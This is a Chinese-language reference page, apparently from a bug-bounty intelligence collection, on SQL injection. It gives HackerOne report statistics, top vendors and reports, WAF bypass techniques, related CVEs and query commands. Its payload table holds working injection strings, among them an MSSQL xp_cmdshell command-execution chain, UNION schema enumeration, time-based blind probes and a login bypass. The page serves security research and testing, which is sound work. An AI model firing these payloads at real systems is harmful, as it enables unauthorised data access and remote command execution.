# SQL注入 · HexBrain 实战情报

> 数据来源：HexBrain 本地库 `hexbrain.db`（HackerOne 公开披露快照，共 15,236 条报告、$5,039,453 赏金、1,811 条 CVE 中 1,781 条带 CISA KEV 标记）。
> 统计口径、已知脏字段与免责说明见合集根目录 [README.md](../README.md)；引用任何数字前请先用 `query_hexbrain.py` 复核。

## 同类报告规模

| 指标 | 数值 | 口径 |
|---|---|---|
| 同类公开报告 | 352 条 | 弱点字段或标题命中本技能关键词 |
| 累计赏金 | $199,707 | 同上 |
| 有赏金报告占比 | 25.6%（90 条） | 同上 |
| 单条平均赏金 | $2,219 | 仅计有赏金样本 |
| 涉及厂商 | 78 家 | 同上 |
| 上位类别报告 | 316 条 | SQLI（316），类别口径，仅供横向对比 |

## 弱点分布（CWE 对齐，按报告数）

| # | 类别 | 弱点 | 报告数 | 累计赏金 |
|---|---|---|---|---|
| 1 | SQLI | SQL Injection | 330 | $180,518 |
| 2 | SQLI | Blind SQL Injection | 1 | $4,134 |
| 3 | SQLI | NoSQL Injection | 1 | — |

## 高产出厂商（同类报告数 Top）

| # | 厂商 | 报告数 | 累计赏金 |
|---|---|---|---|
| 1 | U.S. Dept Of Defense | 78 | $5 |
| 2 | Mail.ru | 48 | $80,400 |
| 3 | Eternal | 12 | $17,600 |
| 4 | LocalTapiola | 12 | $3,650 |
| 5 | Razer | 12 | $20,000 |
| 6 | Node.js third-party modules | 9 | — |
| 7 | Rocket.Chat | 8 | — |
| 8 | Uber | 8 | $13,500 |

## 代表案例（同类，按赏金 Top）

| # | 报告 | 厂商 | 严重度 | 赏金 | 票数 | 标题 |
|---|---|---|---|---|---|---|
| 1 | [383127](https://hackerone.com/reports/383127) | Valve | 严重 | $25,000 | 410 | SQL Injection in report_xml.php through countryFilter[] parameter |
| 2 | [868436](https://hackerone.com/reports/868436) | Mail.ru | 严重 | $15,000 | 631 | Time-Based SQL injection at city-mobil.ru |
| 3 | [881901](https://hackerone.com/reports/881901) | Mail.ru | 严重 | $10,000 | 372 | SQL injection at fleet.city-mobil.ru |
| 4 | [312091](https://hackerone.com/reports/312091) | Yahoo! | 严重 | $8,000 | 430 | SQL Injection in billing report filter endpoint |
| 5 | [852306](https://hackerone.com/reports/852306) | Mail.ru | 严重 | $8,000 | 217 | SQL LIKE clauses wildcard injection |
| 6 | [818972](https://hackerone.com/reports/818972) | Mail.ru | 严重 | $7,500 | 156 | SQL Injection [unauthenticated] with direct output at https://news.mail.ru/ |
| 7 | [786044](https://hackerone.com/reports/786044) | Mail.ru | 严重 | $5,000 | 330 | [windows10.hi-tech.mail.ru]  Blind SQL Injection |
| 8 | [795291](https://hackerone.com/reports/795291) | Mail.ru | 严重 | $5,000 | 93 | turboslim.lady.mail.ru - Blind sql-injection. |
| 9 | [1024773](https://hackerone.com/reports/1024773) | Mail.ru | 严重 | $5,000 | 76 | SQL injection  delivery-club.ru (ClickHouse) |
| 10 | [1547877](https://hackerone.com/reports/1547877) | Aiven Ltd | 严重 | $5,000 | 56 | [Kafka Connect] [JdbcSinkConnector][HttpSinkConnector] RCE by leveraging file upload via SQLite  |

## 可复用的绕过手法

| 手法 | 针对防护 | 漏洞类型 | 厂商 | 赏金 | 原始报告 |
|---|---|---|---|---|---|
| WAF Keyword Filter Bypass using Null Byte and URL Encoding | WAF | SQL Injection | Shopify | $6,500 | [1024](https://hackerone.com/reports/1024) |
| Chunked Transfer Encoding WAF Smuggling | Web application firewalls | SQL Injection | IBM | $4,000 | [312091](https://hackerone.com/reports/312091) |

## 常见 payload 形态

| 分类 | 名称 | payload |
|---|---|---|
| sqli | MSSQL Stacked XP_CMDSHELL RCE | `'; EXEC sp_configure 'show advanced options', 1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE; EXEC xp_cmdshell 'whoami';--` |
| sqli | MySQL Union Schema Discovery | `' UNION SELECT 1,group_concat(table_name),3 FROM information_schema.tables WHERE table_schema=database()-- -` |
| SQLI | PostgreSQL Time-Based Blind Injection | `'; SELECT pg_sleep(10);--` |
| sqli | Time-Based Blind PostgreSQL | `'; SELECT pg_sleep(5)--` |
| SQLI | UNION SELECT Schema Enumeration | `' UNION SELECT null, table_name, column_name FROM information_schema.columns WHERE table_schema=database()-- -` |
| SQLI | Universal Authentication Bypass | `' OR 1=1;-- -` |

## 关联 CVE（含 CISA KEV 在野利用标记）

| CVE | 产品 | 标题 | KEV | EPSS |
|---|---|---|---|---|
| [CVE-2026-21643](https://nvd.nist.gov/vuln/detail/CVE-2026-21643) | FortiClient EMS | Fortinet FortiClient EMS SQL Injection Vulnerability | 是 | 0.9774 |
| [CVE-2026-42208](https://nvd.nist.gov/vuln/detail/CVE-2026-42208) | LiteLLM | BerriAI LiteLLM SQL Injection Vulnerability | 是 | 0.8942 |
| [CVE-2026-9082](https://nvd.nist.gov/vuln/detail/CVE-2026-9082) | Core | Drupal Core SQL Injection Vulnerability | 是 | 0.8938 |
| [CVE-2016-2386](https://nvd.nist.gov/vuln/detail/CVE-2016-2386) | NetWeaver | SAP NetWeaver SQL Injection Vulnerability | 是 | — |
| [CVE-2017-18362](https://nvd.nist.gov/vuln/detail/CVE-2017-18362) | Virtual System/Server Administrator (VSA) | Kaseya VSA SQL Injection Vulnerability | 是 | — |
| [CVE-2018-7841](https://nvd.nist.gov/vuln/detail/CVE-2018-7841) | U.motion Builder | Schneider Electric U.motion Builder SQL Injection Vulnerability | 是 | — |
| [CVE-2019-12989](https://nvd.nist.gov/vuln/detail/CVE-2019-12989) | SD-WAN and NetScaler | Citrix SD-WAN and NetScaler SQL Injection Vulnerability | 是 | — |
| [CVE-2019-7481](https://nvd.nist.gov/vuln/detail/CVE-2019-7481) | SMA100 | SonicWall SMA100 SQL Injection Vulnerability | 是 | — |
| [CVE-2020-12271](https://nvd.nist.gov/vuln/detail/CVE-2020-12271) | SFOS | Sophos SFOS SQL Injection Vulnerability | 是 | — |
| [CVE-2020-17463](https://nvd.nist.gov/vuln/detail/CVE-2020-17463) | Fuel CMS | Fuel CMS SQL Injection Vulnerability | 是 | — |

## 使用边界与复跑方式

- 这些是**已披露、已被厂商收单**的公开案例，用于选点、构造验证思路与判断厂商在意什么，不能推断目标一定存在同类问题。

- 赏金高低反映厂商定价与资产位置（主站 vs 边缘资产），**不等于严重度**；把「高赏金」直接写成「高危」是常见的报告退单原因。

- 复跑与下钻：

```bash

python query_hexbrain.py class SQLI --limit 20

python query_hexbrain.py weakness "sql injection" --limit 20

python query_hexbrain.py cve "SQL Injection" --limit 20

python query_hexbrain.py skill 05 --limit 20

```